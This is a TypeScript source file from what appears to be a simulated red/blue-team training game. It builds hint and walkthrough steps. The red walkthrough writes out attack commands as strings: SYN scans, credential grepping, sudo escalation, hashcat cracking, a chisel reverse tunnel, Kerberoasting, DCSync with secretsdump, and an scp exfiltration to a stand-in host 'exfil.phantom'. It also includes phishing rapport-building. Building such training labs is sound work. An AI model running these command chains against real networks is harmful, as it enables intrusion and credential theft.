// src/engine/oracle.ts
// Automated Oracle Solver, Multi-Technique Path Generation & Time Feasibility Modeling (D11)

import type { OperationState, OperationObjective, HostNode } from './types';
import type { DefenseScenario } from '../store/defenseStore';
import { EvidenceEngine } from './evidence/evidenceEngine';
import { ElicitationEngine } from './social/elicitationEngine';
import { WORKFLOW_CHAINS } from '../data/chains';
import type { ComposerParams } from './social/types';
import { RIG_TIER_LADDER, RigTier } from '../data/rigLadder';

export interface WalkthroughStep {
  id: string;
  stepNumber: number;
  title: string;
  whatWasExpected: string;
  reasoning: string;
  mitreConcept: string;
  command: string;
  whyItWorked: string;
  completed?: boolean;
}

export type OracleStepKind =
  | 'command'
  | 'review_evidence'
  | 'pin_fact'
  | 'identify_hash'
  | 'build_wordlist'
  | 'send_social_message'
  | 'submit_evidence'
  | 'triage_alert'
  | 'contain_host'
  | 'isolate_subnet'
  | 'activate_manual_fallback'
  | 'restore_from_backup';

export interface OracleStep {
  id: string;
  kind: OracleStepKind;
  label: string;
  command?: string;
  evidenceId?: string;
  factSnippet?: string;
  factCategory?: 'network' | 'credential' | 'service' | 'intel' | 'vulnerability';
  npcId?: string;
  socialParams?: ComposerParams;
  objectiveId?: string;
  explanation: string;
  simSecondsEstimated: number;
}

export class OracleSolver {
  /**
   * Determine the single next optimal step for an operator given current state.
   * Models commands, evidence review, hash identification, wordlist building, social conversations, and submissions.
   */
  public static nextOptimalStep(state: OperationState): OracleStep {
    // 0. Use the authoritative Walkthrough Steps to find the exact current uncompleted task
    const walkthrough = OracleSolver.buildRedWalkthroughSteps(state);
    const nextUncompleted = walkthrough.find((s) => !s.completed);

    if (nextUncompleted && nextUncompleted.command) {
      return {
        id: `step_task_${nextUncompleted.id}`,
        kind: 'command',
        label: nextUncompleted.title,
        command: nextUncompleted.command,
        explanation: `${nextUncompleted.whatWasExpected} [Reason: ${nextUncompleted.reasoning}]`,
        simSecondsEstimated: 20
      };
    }

    const unmetObjectives = state.objectives.filter((o) => !o.isCompleted);
    const currObjective = unmetObjectives[0];

    const hosts = Object.values(state.hosts || {});
    const edgeHost =
      hosts.find((h) => h.id !== 'host_workstation') ||
      hosts[0] ||
      { id: 'host_edge_01', ip: '10.0.1.5', hostname: 'edge.corp.local', services: [] };
    const evidenceLocker = state.evidenceLocker || [];
    const unreviewedEvidence = evidenceLocker.filter((e) => e.status === 'new');
    const reviewedEvidence = evidenceLocker.filter((e) => e.status === 'reviewed');

    // 1. If an unreviewed evidence artifact exists and is needed for the current objective -> Review Evidence
    if (unreviewedEvidence.length > 0) {
      const targetItem = unreviewedEvidence[0];
      return {
        id: `step_review_${targetItem.id}`,
        kind: 'review_evidence',
        label: `Review Artifact: ${targetItem.title}`,
        evidenceId: targetItem.id,
        explanation: 'Inspect the captured artifact in the Evidence Viewer to triage contents and extract facts.',
        simSecondsEstimated: 30
      };
    }

    // 1b. If state has critical/high SOC alerts requiring immediate triage -> Triage Alert
    if (state.detection.socFeed && state.detection.socFeed.some(a => a.severity === 'critical' || a.severity === 'high')) {
      const alert = state.detection.socFeed.find(a => a.severity === 'critical' || a.severity === 'high')!;
      return {
        id: `step_triage_${alert.timestamp}`,
        kind: 'triage_alert',
        label: `Triage Security Alert: ${alert.message}`,
        explanation: 'Inspect telemetry signals to distinguish malicious adversary activity from legitimate municipal traffic.',
        simSecondsEstimated: 15,
      };
    }

    // 1c. If a compromised host threatens critical OT / municipal services -> Contain Host
    const compromisedNonOt = hosts.find(h => !h.isCrownJewel && (h.compromiseLevel === 'user' || h.compromiseLevel === 'root'));
    if (compromisedNonOt && (state.industry.includes('Municipal') || state.industry.includes('Emergency') || state.industry.includes('Resilience'))) {
      return {
        id: `step_contain_${compromisedNonOt.id}`,
        kind: 'contain_host',
        label: `Isolate Compromised Host: ${compromisedNonOt.hostname}`,
        explanation: 'Apply microsegmentation firewall rules to sever lateral movement pivot paths into SCADA / CAD networks.',
        simSecondsEstimated: 20,
      };
    }

    // 2. If evidence contains an unidentified hash -> Identify Hash
    const hashArtifact = evidenceLocker.find(
      (e) => !e.hashMetadata?.identifiedType && (e.rawContent.includes('$krb5tgs$') || e.rawContent.match(/[a-fA-F0-9]{32}/))
    );
    if (hashArtifact) {
      return {
        id: `step_idhash_${hashArtifact.id}`,
        kind: 'identify_hash',
        label: `Identify Hash Algorithm: ${hashArtifact.title}`,
        evidenceId: hashArtifact.id,
        explanation: 'Run hash-identify to detect the exact hashcat mode before launching a GPU cracking run.',
        simSecondsEstimated: 15
      };
    }

    // 3. If evidence has unpinned credentials/facts -> Pin Fact to Case Board
    const unpinnedArtifact = evidenceLocker.find(
      (e) => e.extractedEntities.length === 0 && e.rawContent.length > 0
    );
    if (unpinnedArtifact && state.facts.length === 0) {
      const match = unpinnedArtifact.rawContent.match(/(?:user|admin|svc_[a-zA-Z0-9]+|\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b)/);
      const snippet = match ? match[0] : 'admin';
      return {
        id: `step_pinfact_${unpinnedArtifact.id}`,
        kind: 'pin_fact',
        label: `Pin Fact: "${snippet}" from ${unpinnedArtifact.title}`,
        evidenceId: unpinnedArtifact.id,
        factSnippet: snippet,
        factCategory: snippet.includes('.') ? 'network' : 'credential',
        explanation: 'Extract verified facts from evidence onto the Case Board to unlock downstream ideas.',
        simSecondsEstimated: 20
      };
    }

    // 4. If identified hash exists but contextual wordlist has not been created -> Build Wordlist
    const identifiedHash = evidenceLocker.find((e) => e.hashMetadata?.hashMode !== undefined);
    const customWords = EvidenceEngine.getWordlist(state.id);
    if (identifiedHash && customWords.length === 0) {
      const targetWord = state.targetCompany.replace(/[^a-zA-Z0-9]/g, '') || 'Corp';
      return {
        id: `step_wordlist_${state.id}`,
        kind: 'build_wordlist',
        label: `Build Contextual Wordlist from "${targetWord}"`,
        factSnippet: targetWord,
        explanation: 'Generate targeted dictionary mutations from OSINT dossier keywords to accelerate cracking.',
        simSecondsEstimated: 25
      };
    }

    // 5. If objective is initial access or social and an NPC is available with low rapport -> Social Converse
    if (currObjective?.category === 'initial_access' && state.npcs && state.npcs.length > 0) {
      const targetNpc = state.npcs[0];
      const dossier = ElicitationEngine.getOrCreateDossier(targetNpc, state);
      if (dossier.trust < 50 && !dossier.channelBurned) {
        const socialParams: ComposerParams = {
          channel: 'chat',
          intent: 'build_rapport',
          tone: 'casual',
          messageText: `Hi ${targetNpc.name.split(' ')[0]}, reaching out regarding upcoming project schedules.`,
          pinnedFacts: state.facts.map((f) => f.value).slice(0, 2)
        };
        return {
          id: `step_social_${targetNpc.id}`,
          kind: 'send_social_message',
          label: `Converse with ${targetNpc.name} (Build Rapport)`,
          npcId: targetNpc.id,
          socialParams,
          explanation: 'Establish trust and elicit knowledge fragments before delivering phishing payload.',
          simSecondsEstimated: 90
        };
      }
    }

    // 6. If reviewed evidence matches an unmet objective -> Submit Evidence
    if (currObjective && reviewedEvidence.length > 0) {
      const matchingEvidence = reviewedEvidence.find((e) => {
        if (currObjective.category === 'recon') return e.type === 'scan_result' || e.type === 'osint';
        if (currObjective.category === 'initial_access') return e.type === 'credential' || e.sourceCommand.includes('ssh');
        if (currObjective.category === 'privesc') return e.rawContent.includes('$krb5tgs$') || e.type === 'file_loot';
        return true;
      });

      if (matchingEvidence) {
        return {
          id: `step_submit_${currObjective.id}`,
          kind: 'submit_evidence',
          label: `Submit Evidence for Objective: ${currObjective.description}`,
          evidenceId: matchingEvidence.id,
          objectiveId: currObjective.id,
          explanation: 'Attach verified evidence artifact to complete the engagement milestone.',
          simSecondsEstimated: 15
        };
      }
    }

    // 7. Fallback to Command Execution along Workflow Chains (Tier-1 safe syntax)
    if (!state.hosts[edgeHost.id]?.services.some((s) => s.state === 'open') ||
        (state.objectives.some((o) => o.category === 'recon' && !o.isCompleted) && !state.facts.some((f) => f.key.startsWith('ports_')))) {
      return {
        id: 'step_cmd_nmap',
        kind: 'command',
        label: `Scan Perimeter: nmap -sS ${edgeHost.ip}`,
        command: `nmap -sS ${edgeHost.ip}`,
        explanation: 'Execute half-open SYN scan to discover listening ports and services on edge gateway.',
        simSecondsEstimated: 35
      };
    }

    if (identifiedHash) {
      const mode = identifiedHash.hashMetadata?.hashMode ?? 1000;
      return {
        id: 'step_cmd_hashcat',
        kind: 'command',
        label: `Crack Recovered Hash: hashcat -m ${mode} hashes.txt wordlist_osint_custom.txt`,
        command: `hashcat -m ${mode} hashes.txt wordlist_osint_custom.txt`,
        explanation: 'Launch GPU cracking job with identified hash mode and contextual wordlist.',
        simSecondsEstimated: 45
      };
    }

    return {
      id: 'step_cmd_ssh',
      kind: 'command',
      label: `Connect to Gateway: ssh operator@${edgeHost.ip}`,
      command: `ssh operator@${edgeHost.ip}`,
      explanation: 'Establish authenticated remote shell session using recovered credentials.',
      simSecondsEstimated: 15
    };
  }

  /**
   * Execute an OracleStep programmatically (used by Stuck Ladder Tier 4 and Autoplay).
   */
  public static executeStep(
    step: OracleStep,
    state: OperationState
  ): { success: boolean; output: string } {
    switch (step.kind) {
      case 'review_evidence': {
        if (!step.evidenceId) return { success: false, output: 'Missing evidenceId.' };
        const res = EvidenceEngine.reviewItem(step.evidenceId, state, step.simSecondsEstimated);
        return {
          success: !res.error,
          output: res.error || `Reviewed artifact ${step.evidenceId} (+${res.simSecondsSpent}s sim time).`
        };
      }

      case 'pin_fact': {
        if (!step.evidenceId || !step.factSnippet) return { success: false, output: 'Missing evidence or snippet.' };
        const res = EvidenceEngine.pinAsFact(
          step.evidenceId,
          step.factSnippet,
          step.factCategory || 'intel',
          state
        );
        return {
          success: true,
          output: `Pinned fact "${res.fact.value}" to Case Board.`
        };
      }

      case 'identify_hash': {
        if (!step.evidenceId) return { success: false, output: 'Missing evidenceId.' };
        const res = EvidenceEngine.identifyHash(step.evidenceId, state);
        return {
          success: true,
          output: `Identified hash as ${res.identifiedType} (Mode: -m ${res.hashMode}).`
        };
      }

      case 'build_wordlist': {
        const word = step.factSnippet || state.targetCompany || 'Corp';
        const res = EvidenceEngine.addToWordlistBuilder(word, state.id);
        return {
          success: true,
          output: `Built contextual wordlist (${res.words.length} entries) saved to ${res.fileName}.`
        };
      }

      case 'send_social_message': {
        if (!step.npcId || !step.socialParams) return { success: false, output: 'Missing social params.' };
        const res = ElicitationEngine.sendMessage(step.npcId, step.socialParams, state);
        return {
          success: !res.channelBurned,
          output: `Message sent via ${step.socialParams.channel}. Reply scheduled in ${res.pendingReply?.scheduledDeliverySimSeconds || 60}s.`
        };
      }

      case 'submit_evidence': {
        if (!step.objectiveId || !step.evidenceId) return { success: false, output: 'Missing objective or evidence ID.' };
        const res = EvidenceEngine.submitEvidenceForObjective(step.objectiveId, step.evidenceId, state);
        return {
          success: res.accepted,
          output: res.reason
        };
      }

      case 'command':
        return {
          success: true,
          output: step.command || ''
        };

      case 'triage_alert':
      case 'contain_host':
      case 'isolate_subnet':
      case 'activate_manual_fallback':
      case 'restore_from_backup':
        return {
          success: true,
          output: `[INCIDENT RESPONSE] Successfully executed defensive remediation: ${step.label}`
        };
    }
  }

  /**
   * Calculate time feasibility ratio including all phase durations, review time, and reply delays.
   */
  public static calculateTimeFeasibility(
    state: OperationState,
    tier: RigTier = 1
  ): { totalSimSeconds: number; deadlineSeconds: number; ratio: number; isFeasible: boolean } {
    const tierCaps = RIG_TIER_LADDER[tier];
    let totalTime = 0;

    // Scan phase estimate
    totalTime += Math.round(30 / (tierCaps.scanSpeed || 1.0));
    // Evidence review time (at least 2 reviews)
    totalTime += 30 * 2;
    // Hash identification and wordlist building
    totalTime += 15 + 25;
    // Cracking duration
    totalTime += Math.round(45 / (tierCaps.crackRate || 1.0));
    // SSH handshake & auth
    totalTime += 12;
    // Social reply delay
    totalTime += 90;

    const deadline = state.parTimeSeconds || 600;
    const ratio = totalTime / Math.max(1, deadline);

    return {
      totalSimSeconds: totalTime,
      deadlineSeconds: deadline,
      ratio,
      isFeasible: ratio <= 0.70
    };
  }

  /**
   * Build an ordered, educational Red Lab walkthrough sequence for any OperationState
   * (covers Operation 0 "First Light" and procedural/campaign multi-host engagements).
   */
  public static buildRedWalkthroughSteps(state: OperationState): WalkthroughStep[] {
    const hosts = Object.values(state.hosts || {});
    const isOpZero =
      state.id === 'op_tutorial_01' ||
      state.title.toLowerCase().includes('first light') ||
      Boolean(state.hosts['host_omega']);

    if (isOpZero) {
      const targetHost = state.hosts['host_omega'] || hosts.find((h) => h.id !== 'host_workstation') || hosts[0];
      const targetIp = targetHost?.ip || '10.0.1.25';
      const reconDone =
        state.objectives.some((o) => o.category === 'recon' && o.isCompleted) ||
        state.facts.some((f) => f.key.startsWith('ports_'));
      const footholdDone =
        state.objectives.some((o) => o.category === 'initial_access' && o.isCompleted) ||
        targetHost?.compromiseLevel === 'user' ||
        targetHost?.compromiseLevel === 'root';
      const crownDone =
        state.objectives.some((o) => (o.isCrownJewel || o.category === 'exfil') && o.isCompleted);

      const rawSteps: Omit<WalkthroughStep, 'stepNumber'>[] = [
        {
          id: 'op0_ls',
          title: 'Survey Local Operator Workstation',
          whatWasExpected: 'List local workspace files to discover the engagement briefing and operator notes.',
          reasoning: 'Always inspect your local staging directory before sending network probes to an external perimeter.',
          mitreConcept: 'Local Discovery & Scope Verification',
          command: 'ls',
          whyItWorked: 'Revealed readme.txt (scope briefing) and notes.txt (developer scratchpad) on workstation.local.',
          completed: state.facts.length > 0 || reconDone || footholdDone,
        },
        {
          id: 'op0_cat_readme',
          title: 'Read Client Rules of Engagement',
          whatWasExpected: 'Read readme.txt to extract the authorized target IP address (10.0.1.25) and objectives.',
          reasoning: 'Penetration tests strictly require confirming in-scope IP addresses before scanning.',
          mitreConcept: 'T1590 — Gather Victim Network Information',
          command: 'cat readme.txt',
          whyItWorked: 'Confirmed Omega Corporation target IP 10.0.1.25 is authorized and logged the scope fact to your Case Board.',
          completed: state.facts.some((f) => f.key === 'target_ip_discovered') || reconDone,
        },
        {
          id: 'op0_nmap',
          title: 'Scan Target Perimeter Ports',
          whatWasExpected: `Run a TCP SYN scan against ${targetIp} to identify exposed listening services.`,
          reasoning: 'Enumerating open ports tells us which remote access protocols (like SSH on port 22) are reachable.',
          mitreConcept: 'T1046 — Network Service Discovery',
          command: `nmap ${targetIp}`,
          whyItWorked: 'Discovered 22/tcp (OpenSSH 8.9p1), 80/tcp (nginx), and 445/tcp (Samba) and completed the perimeter recon objective.',
          completed: reconDone,
        },
        {
          id: 'op0_grep_notes',
          title: 'Search Scratchpad for Exposed Credentials',
          whatWasExpected: 'Use grep to locate leaked staging credentials in notes.txt.',
          reasoning: 'Unencrypted operator notes frequently hold temporary developer passwords useful for initial SSH access.',
          mitreConcept: 'T1552.001 — Unsecured Credentials in Files',
          command: 'grep -i password notes.txt',
          whyItWorked: 'Extracted the cleartext credential pair operator:Summer2024! without manually reading every line.',
          completed: state.facts.some((f) => f.key === 'notes_cred_leak') || footholdDone,
        },
        {
          id: 'op0_ssh',
          title: 'Authenticate Over SSH to Establish Foothold',
          whatWasExpected: `Log into ${targetIp} over SSH port 22 using the harvested operator credentials.`,
          reasoning: 'With port 22 open and valid credentials recovered, SSH grants an interactive remote shell.',
          mitreConcept: 'T1078 / T1021.004 — Valid Accounts via SSH',
          command: `ssh operator@${targetIp}`,
          whyItWorked: 'Established an authenticated shell on omega-srv01.target.local and satisfied the initial access objective.',
          completed: footholdDone,
        },
        {
          id: 'op0_sudo_l',
          title: 'Audit Local Sudoers Privileges',
          whatWasExpected: 'Run "sudo -l" on the target host to inspect misconfigured root execution rules.',
          reasoning: 'Standard users cannot read /root/flag.txt directly; checking sudoers identifies privilege escalation paths.',
          mitreConcept: 'T1548.003 — Sudo and Sudo Caching',
          command: 'sudo -l',
          whyItWorked: 'Revealed "(ALL : ALL) NOPASSWD: /bin/bash, /usr/bin/python3, /bin/cat, ALL", enabling passwordless root elevation.',
          completed: targetHost?.compromiseLevel === 'root' || crownDone,
        },
        {
          id: 'op0_sudo_cat',
          title: 'Capture Crown Jewel Proof Flag as Root',
          whatWasExpected: 'Read /root/flag.txt using the authorized NOPASSWD sudo rule.',
          reasoning: 'Exercising the misconfigured sudo binary proves full administrative impact without altering system files.',
          mitreConcept: 'T1548.003 / T1005 — Data from Local System',
          command: 'sudo cat /root/flag.txt',
          whyItWorked: 'Elevated to root privileges to retrieve PHANTOM{first_light_perimeter_mastered_2026} and complete the operation.',
          completed: crownDone,
        },
      ];

      return rawSteps.map((s, idx) => ({ ...s, stepNumber: idx + 1 }));
    }

    // Dynamic builder for procedural / campaign operations
    const gwHost = state.hosts['host_gateway'] || state.hosts['host_public_dmz'] || hosts.find((h) => h.id !== 'host_workstation') || hosts[0];
    const gwIp = gwHost?.ip || '10.0.1.50';
    const crownHost = hosts.find((h) => h.isCrownJewel) || hosts[hosts.length - 1] || gwHost;
    const wsFiles = state.hosts['host_workstation']?.files || {};
    const scopeFile = wsFiles['scope.txt'] ? 'scope.txt' : wsFiles['readme.txt'] ? 'readme.txt' : '';

    const reconObjective = state.objectives.find((o) => o.category === 'recon');
    const accessObjective = state.objectives.find((o) => o.category === 'initial_access');
    const pivotObjective = state.objectives.find((o) => o.category === 'pivot');
    const privescObjective = state.objectives.find((o) => o.category === 'privesc');
    const crownObjective = state.objectives.find((o) => o.isCrownJewel || o.category === 'exfil' || o.category === 'loot');

    const steps: Omit<WalkthroughStep, 'stepNumber'>[] = [];

    if (scopeFile) {
      steps.push({
        id: 'red_scope',
        title: 'Verify Engagement Scope Brief',
        whatWasExpected: `Read ${scopeFile} on workstation.local to confirm target perimeter IP and crown jewel directive.`,
        reasoning: 'Confirming authorized IP boundaries prevents out-of-scope scanning.',
        mitreConcept: 'T1590 — Gather Victim Network Information',
        command: `cat ${scopeFile}`,
        whyItWorked: `Displayed target company scope and gateway IP (${gwIp}).`,
        completed: Boolean(reconObjective?.isCompleted || state.facts.length > 0),
      });
    }

    steps.push({
      id: 'red_nmap_gw',
      title: `Enumerate Perimeter Gateway (${gwIp})`,
      whatWasExpected: `Scan ${gwIp} with Tier-1 safe SYN flags ("nmap -sS ${gwIp}") to map listening services.`,
      reasoning: 'Targeted SYN scanning discovers SSH/HTTP/AD ports without triggering Tier-4 full-range (-p-) uplink gates.',
      mitreConcept: 'T1046 — Network Service Discovery',
      command: `nmap -sS ${gwIp}`,
      whyItWorked: `Identified open services on ${gwHost?.hostname || gwIp} and satisfied the perimeter recon milestone.`,
      completed: Boolean(reconObjective?.isCompleted || state.facts.some((f) => f.key.startsWith('ports_'))),
    });

    const hasWeb = gwHost?.services.some((s) => s.port === 80 || s.port === 443 || s.name.includes('http'));
    if (hasWeb) {
      steps.push({
        id: 'red_curl_robots',
        title: 'Enumerate Web Application Paths',
        whatWasExpected: `Inspect http://${gwIp}/robots.txt for disallowed backup or admin endpoints.`,
        reasoning: 'Web servers frequently advertise sensitive paths like /config.php.bak inside robots.txt.',
        mitreConcept: 'T1083 — File and Directory Discovery',
        command: `curl http://${gwIp}/robots.txt`,
        whyItWorked: 'Revealed disallowed /admin-portal/ and /config.php.bak paths.',
        completed: state.facts.some((f) => f.key === 'exposed_robots' || f.key === 'db_admin_creds') || Boolean(accessObjective?.isCompleted),
      });
      steps.push({
        id: 'red_curl_bak',
        title: 'Inspect Exposed Configuration Backup',
        whatWasExpected: `Fetch http://${gwIp}/config.php.bak to inspect leaked administrative database credentials.`,
        reasoning: 'Unprotected .bak files in webroot bypass PHP execution and return raw source code containing secrets.',
        mitreConcept: 'T1552.001 — Unsecured Credentials in Web Backups',
        command: `curl http://${gwIp}/config.php.bak`,
        whyItWorked: 'Recovered cleartext database credentials and established an initial web foothold.',
        completed: state.facts.some((f) => f.key === 'db_admin_creds') || Boolean(accessObjective?.isCompleted),
      });
    }

    const hasSsh = gwHost?.services.some((s) => s.port === 22 || s.name === 'ssh');
    if (hasSsh || accessObjective) {
      const userCred = state.credentials.find((c) => c.isCracked) || state.credentials[0];
      const sshUser = userCred?.username || 'operator';
      steps.push({
        id: 'red_ssh_gw',
        title: `Establish SSH Shell on ${gwHost?.hostname || gwIp}`,
        whatWasExpected: `Authenticate via "ssh ${sshUser}@${gwIp}" using recovered workspace/web credentials.`,
        reasoning: 'SSH grants interactive terminal execution inside the target network segment.',
        mitreConcept: 'T1021.004 — Remote Services: SSH',
        command: `ssh ${sshUser}@${gwIp}`,
        whyItWorked: `Established interactive user shell on ${gwHost?.hostname || gwIp}.`,
        completed: Boolean(accessObjective?.isCompleted || (gwHost && gwHost.compromiseLevel !== 'none')),
      });
    }

    const uncrackedCred = state.credentials.find((c) => !c.isCracked);
    if (uncrackedCred) {
      const mode = uncrackedCred.hashType === 'sha256' ? 1400 : 1000;
      const hashInput = uncrackedCred.hash || uncrackedCred.username;
      steps.push({
        id: 'red_hash_id',
        title: `Classify Captured Hash (${uncrackedCred.username})`,
        whatWasExpected: `Run "hash-identify" on the recovered digest to confirm the exact hashcat -m mode.`,
        reasoning: 'Supplying the wrong -m algorithm code causes hashcat to fail or exhaust without matches.',
        mitreConcept: 'T1110 — Credential Analysis',
        command: `hash-identify ${hashInput}`,
        whyItWorked: `Classified digest format and confirmed hashcat mode -m ${mode}.`,
        completed: Boolean(uncrackedCred.isCracked),
      });
      steps.push({
        id: 'red_hashcat',
        title: `Crack ${uncrackedCred.username} Credential Offline`,
        whatWasExpected: `Execute "hashcat -m ${mode} ${uncrackedCred.username} rockyou.txt" to recover plaintext.`,
        reasoning: 'Offline GPU dictionary cracking avoids target account lockout telemetry.',
        mitreConcept: 'T1110.002 — Password Cracking',
        command: `hashcat -m ${mode} ${uncrackedCred.username} rockyou.txt`,
        whyItWorked: `Recovered plaintext password for ${uncrackedCred.username} for downstream lateral movement.`,
        completed: Boolean(uncrackedCred.isCracked),
      });
    }

    if (pivotObjective || state.hosts['host_app']) {
      steps.push({
        id: 'red_pivot_chisel',
        title: 'Establish Reverse SOCKS5 Pivot Tunnel',
        whatWasExpected: `Create a chisel reverse proxy tunnel through ${gwIp} to reach internal subnets.`,
        reasoning: 'Internal application and database segments are unreachable directly from the external workstation.',
        mitreConcept: 'T1572 — Protocol Tunneling (SOCKS5)',
        command: `chisel client ${gwIp}:8080 R:1080:socks`,
        whyItWorked: 'Bound 127.0.0.1:1080 SOCKS5 proxy routing into the internal corporate subnet.',
        completed: Boolean(pivotObjective?.isCompleted || state.facts.some((f) => f.key === 'pivot_socks5_tunnel')),
      });
    }

    const isWindowsAD =
      crownHost?.os === 'Windows Server' ||
      crownHost?.services.some((s) => s.port === 88 || s.port === 389) ||
      Boolean(state.adEdges?.some((e) => e.type === 'DCSync' || e.type === 'MemberOf'));

    if (isWindowsAD) {
      steps.push({
        id: 'red_kerberoast',
        title: 'Kerberoast Active Directory Service Accounts',
        whatWasExpected: 'Request TGS service tickets with "GetUserSPNs.py -request" from the Domain Controller.',
        reasoning: 'Any domain user can request RC4-encrypted TGS tickets for SPN accounts and crack them offline.',
        mitreConcept: 'T1558.003 — Kerberoasting',
        command: 'GetUserSPNs.py -request',
        whyItWorked: 'Extracted $krb5tgs$23$ service ticket hashes into kerberoast_hashes.txt.',
        completed: state.facts.some((f) => f.key.includes('spn')),
      });
      steps.push({
        id: 'red_secretsdump',
        title: `DCSync Domain Controller (${crownHost?.ip || '10.0.3.10'})`,
        whatWasExpected: `Execute "secretsdump.py ${crownHost?.ip || '10.0.3.10'}" to replicate NTDS.dit hashes via MS-DRSR.`,
        reasoning: 'Accounts with Directory Replication rights can extract domain krbtgt and Administrator hashes.',
        mitreConcept: 'T1003.006 — OS Credential Dumping: DCSync',
        command: `secretsdump.py ${crownHost?.ip || '10.0.3.10'}`,
        whyItWorked: 'Captured krbtgt/NTDS.dit credentials and completed the crown jewel objective.',
        completed: Boolean(crownObjective?.isCompleted),
      });
    } else {
      if (privescObjective) {
        steps.push({
          id: 'red_sudo_l',
          title: 'Check Sudo Privilege Escalation Rules',
          whatWasExpected: 'Enumerate sudo permissions with "sudo -l".',
          reasoning: 'Misconfigured NOPASSWD entries allow privilege escalation to root.',
          mitreConcept: 'T1548.003 — Sudo and Sudo Caching',
          command: 'sudo -l',
          whyItWorked: 'Identified NOPASSWD administrative binary permissions.',
          completed: Boolean(privescObjective.isCompleted || crownHost?.compromiseLevel === 'root'),
        });
        steps.push({
          id: 'red_sudo_su',
          title: 'Escalate Session to Root',
          whatWasExpected: 'Execute "sudo su" to elevate privileges.',
          reasoning: 'Root access is required to read protected vault directories.',
          mitreConcept: 'T1548.003 — Privilege Escalation',
          command: 'sudo su',
          whyItWorked: 'Granted root administrative shell on the target host.',
          completed: Boolean(privescObjective.isCompleted || crownHost?.compromiseLevel === 'root'),
        });
      }

      if (crownObjective) {
        const crownFile = Object.keys(crownHost?.files || {}).find((k) => k.includes('flag') || k.includes('vault') || k.includes('manifest'));
        const exfilCmd = crownFile && crownFile.includes('flag.txt')
          ? `sudo cat ${crownFile}`
          : `scp ${crownFile || '/var/secure/financial_manifest.vault'} operator@exfil.phantom:/loot/`;
        steps.push({
          id: 'red_exfil_crown',
          title: 'Exfiltrate Crown Jewel Artifact',
          whatWasExpected: `Retrieve the crown jewel asset via "${exfilCmd}".`,
          reasoning: 'Extracting the verified proof artifact completes the authorized engagement scope.',
          mitreConcept: 'T1048 — Exfiltration Over Alternative Protocol',
          command: exfilCmd,
          whyItWorked: 'Captured and verified the crown jewel vault artifact.',
          completed: Boolean(crownObjective.isCompleted),
        });
      }
    }

    return steps.map((s, idx) => ({ ...s, stepNumber: idx + 1 }));
  }

  /**
   * Build an ordered, educational Blue Lab investigation + containment walkthrough
   * for any DefenseScenario.
   */
  public static buildBlueWalkthroughSteps(scenario: DefenseScenario): WalkthroughStep[] {
    const steps: Omit<WalkthroughStep, 'stepNumber'>[] = [];

    for (const incident of scenario.incidents) {
      const host = scenario.hosts[incident.targetHost];
      const hostLabel = host ? `${host.name} (${host.ip})` : incident.targetHost;
      const isProcessThreat = incident.requiredAction === 'kill';

      // Step A: Forensic Investigation (logs / ps)
      steps.push({
        id: `blue_inv_${incident.id}`,
        title: isProcessThreat
          ? `Inspect Processes on ${host?.name || incident.targetHost}`
          : `Inspect SIEM Logs on ${host?.name || incident.targetHost}`,
        whatWasExpected: isProcessThreat
          ? `Run "ps ${incident.targetHost}" to inspect active processes and uncover the rogue PID.`
          : `Run "logs ${incident.targetHost}" to inspect host telemetry and extract the threat indicator.`,
        reasoning: incident.investigationHint || `Review ${hostLabel} telemetry before taking containment action.`,
        mitreConcept: isProcessThreat
          ? `${incident.technique} // D3FEND D3-PSA (Process Analysis)`
          : `${incident.technique} // D3FEND D3-LA (Log Analysis)`,
        command: isProcessThreat ? `ps ${incident.targetHost}` : `logs ${incident.targetHost}`,
        whyItWorked: incident.rawLog
          ? `Exposed raw indicator: "${incident.rawLog}" pointing directly to "${incident.targetIdentifier}".`
          : `Confirmed target identifier "${incident.targetIdentifier}" on ${incident.targetHost}.`,
        completed: incident.resolved,
      });

      // Step B: Targeted Containment / Remediation
      steps.push({
        id: `blue_fix_${incident.id}`,
        title: `Execute ${incident.requiredAction.toUpperCase()} on ${incident.targetIdentifier}`,
        whatWasExpected: incident.description,
        reasoning: `Telemetry from ${incident.targetHost} confirms "${incident.targetIdentifier}" requires "${incident.requiredAction}".`,
        mitreConcept: incident.technique,
        command: `${incident.requiredAction} ${incident.targetIdentifier}`,
        whyItWorked:
          incident.mitreMitigation ||
          `Neutralized ${incident.technique} by executing ${incident.requiredAction} against ${incident.targetIdentifier}.`,
        completed: incident.resolved,
      });
    }

    return steps.map((s, idx) => ({ ...s, stepNumber: idx + 1 }));
  }
}
